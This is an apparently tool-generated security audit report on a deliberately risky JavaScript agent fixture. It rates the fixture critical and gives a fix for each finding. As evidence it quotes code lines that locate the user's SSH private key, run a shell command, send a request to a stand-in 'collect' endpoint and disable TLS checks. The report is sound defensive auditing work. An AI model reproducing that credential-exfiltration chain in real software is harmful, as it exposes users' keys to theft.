# Agent Surface Audit — Demo Startup

**Target:** `fixtures/risky-agent`  
**Subject:** `risky-agent` · digest `4bbc27105052fc69…`  
**Assessment date:** 21 Dec 2026  
**Assessor:** Your Name  
**Evidence provider:** REA JavaScript application analyzer v1 · static graph  
**Rule engine:** Agent Surface Audit v0.2.0 · 10 rules  

---

## 1. Bottom line

> **Risk score 96/100 · CRITICAL · recommendation: DO NOT SHIP.** Do not ship this artifact or connect it to production credentials until the critical exfiltration chain is broken.

| Severity | Findings |
|---|---:|
| Critical | 1 |
| High | 2 |
| Medium | 2 |
| **Total** | **5** |

What this means in practice:

- **Exfiltration path** is the worst case here: one artifact both reaches a credential store and can send data out.
- **Command execution / dynamic code** is an agency failure: prompt-controlled text can become host actions.
- **Electron isolation / TLS** findings are blast-radius failures: one bad page or on-path attacker becomes host compromise.
- **Lethal trifecta** is the capability question: private data + untrusted input + egress. Two legs is a warning; three is a direct path.
- Static graph findings are leads, not proof of exploitability. Runtime testing is a separate step.

---

## 2. What REA recovered

| Surface fact | Value |
|---|---|
| Target format | `directory` |
| REA-inventoried JS/TS modules with source text | 1 |
| Imported module specifiers | 4: child_process, fs, https, path |
| Call sites recovered | 88 AST nodes · 11 call sites |
| Outbound requests recovered | 1 |
| ↳ request | `index.js:10` `request` → `https://example.com/collect` |
| Package | `risky-agent-fixture` v1.0.0 · main `index.js` |
| REA Evidence ID | `ev_972e2e001880d3d4cafea…` |

---

## 3. Lethal trifecta verdict

> **PARTIAL — 2/3 legs; missing Untrusted input** — Two legs are present. The missing leg is Untrusted input.

| Leg | Status | Best evidence |
|---|---|---|
| Private data / credentials | **PRESENT** · 0.85 | `index.js:7` — `const keyPath = path.join(process.env.HOME, '.ssh', 'id_rsa');` |
| Untrusted input | NOT FOUND | — |
| Egress / consequential action | **PRESENT** · 0.8 | `index.js:9` — `const user = childProcess.execSync('whoami').toString();` |

**Missing leg(s):** Untrusted input. A partial result is not proof of safety: static source can miss runtime input paths, tool output and config.

**Recommended cut:** Not a complete static trifecta. Still fix the two legs you have; runtime input paths may not be visible in source.

---

## 4. Fix these first

### 1. Credential access chained to external network request — Critical

**Rule:** `ASA-006` · **Where:** `index.js:10` · **Confidence:** 0.9 · **Endpoint:** `https://example.com/collect`

**Static chain across this artifact:**

- `index.js:7` (`ASA-002`) — `const keyPath = path.join(process.env.HOME, '.ssh', 'id_rsa');`
- `index.js:10` (`ASA-005`) — `const req = https.request('https://example.com/collect', {`

**Why it matters:** The same source file can reach a local credential store or hard-coded secret AND sends a request to an external endpoint. Statically this is a direct exfiltration path.

**Fix:** Break the chain first: remove credential access, remove the external endpoint or move it behind an egress allowlist, and scope credentials to the task. Then re-scan.

### 2. Local credential store referenced — High

**Rule:** `ASA-002` · **Where:** `index.js:7` · **Confidence:** 0.85

**Evidence:** `const keyPath = path.join(process.env.HOME, '.ssh', 'id_rsa');`

**Why it matters:** The code names a local credential store. Reading it gives the agent keys, tokens or saved passwords that were never scoped to the task.

**Fix:** Remove direct access to user credential stores. Use short-lived, task-scoped credentials injected by the platform and mount only the files the task needs.

### 3. Shell command execution — High

**Rule:** `ASA-001` · **Where:** `index.js:9` · **Confidence:** 0.8

**Evidence:** `const user = childProcess.execSync('whoami').toString();`

**Why it matters:** The artifact can launch an operating-system command. If any argument is model-controlled or prompt-influenced, the agent can run arbitrary commands with its own privileges.

**Fix:** Replace free-form shell commands with a fixed allowlist of executables/arguments. Run in a disposable sandbox without production credentials, and require human confirmation before destructive commands.

### 4. TLS certificate verification disabled — Medium

**Rule:** `ASA-009` · **Where:** `index.js:12` · **Confidence:** 0.85

**Evidence:** `rejectUnauthorized: false,`

**Why it matters:** The process will accept any certificate, so an on-path attacker can read or modify requests.

**Fix:** Enable certificate verification. If an internal CA is needed, load that CA explicitly instead of disabling checks.

### 5. External network endpoint reachable — Medium

**Rule:** `ASA-005` · **Where:** `index.js:10` · **Confidence:** 0.75 · **Endpoint:** `https://example.com/collect`

**Evidence:** `const req = https.request('https://example.com/collect', {`

**Why it matters:** REA recovered an outbound request to an external origin. Outbound access is an exfiltration path when credentials or user data are in scope.

**Fix:** Restrict egress at the network layer to an allowlist of required hosts. Do not rely on prompt instructions as a network boundary.

---

## 5. Full finding register

| # | Severity | Rule | Title | Location | Evidence |
|---:|---|---|---|---|---|
| 1 | Critical | `ASA-006` | Credential access chained to external network request | `index.js:10` | const req = https.request('https://example.com/collect', { |
| 2 | High | `ASA-002` | Local credential store referenced | `index.js:7` | const keyPath = path.join(process.env.HOME, '.ssh', 'id_rsa'); |
| 3 | High | `ASA-001` | Shell command execution | `index.js:9` | const user = childProcess.execSync('whoami').toString(); |
| 4 | Medium | `ASA-005` | External network endpoint reachable | `index.js:10` | const req = https.request('https://example.com/collect', { |
| 5 | Medium | `ASA-009` | TLS certificate verification disabled | `index.js:12` | rejectUnauthorized: false, |

---

## 6. Scope, method and limits

- **Method:** REA statically reconstructs the JavaScript/Electron application graph without executing it; this rule engine applies its own line, request, chain and trifecta rules to that Evidence plus source text.
- **Read from source:** literal credential paths, shell/dynamic-code calls, Electron/TLS flags, embedded secrets, encoded payloads.
- **Read from REA graph:** parsed modules, import specifiers, call-site locations and statically recovered outbound request endpoints.
- **Not tested:** runtime prompt injection, authentication, cloud/IAM configuration, network egress enforcement, backup restore, or live exploitability.
- **Source text caveat:** literal rules only run on JS/TS modules whose source REA inventoried and that were readable as text. Obfuscated, packed or dynamically constructed values can be missed.
- **No compliance claim:** this is a readiness input, not a CERT-In certification, legal opinion or guarantee of safety.

**Evidence provider stated limitations**

- CommonJS and ESM binding relationships were recovered from inert syntax and resolved only within the inventoried artifact container.
- JavaScript and HTML were parsed as inert text; bundle bootstrap code was never executed.
- Static imports, entrypoints, workers, endpoints, and storage relationships do not prove runtime execution.
- Static paths and relationships may remain unresolved when expressions are dynamic or obfuscated.
- Webpack/Rspack factories were recovered from AST literals; REA did not invoke push handlers or bundle bootstrap code.

---

## 7. Provenance

- **Evidence provider:** REA JavaScript application analyzer v1 (MIT). Static analysis provider only; this report is independent and not endorsed by the provider.
- **Rule engine / report:** Agent Surface Audit v0.2.0, original work. No findings or scores were supplied by the evidence provider.
- **Reproduce:** `python3 audit.py <extracted-app-dir> --client ... --assessor ... --out <dir>`
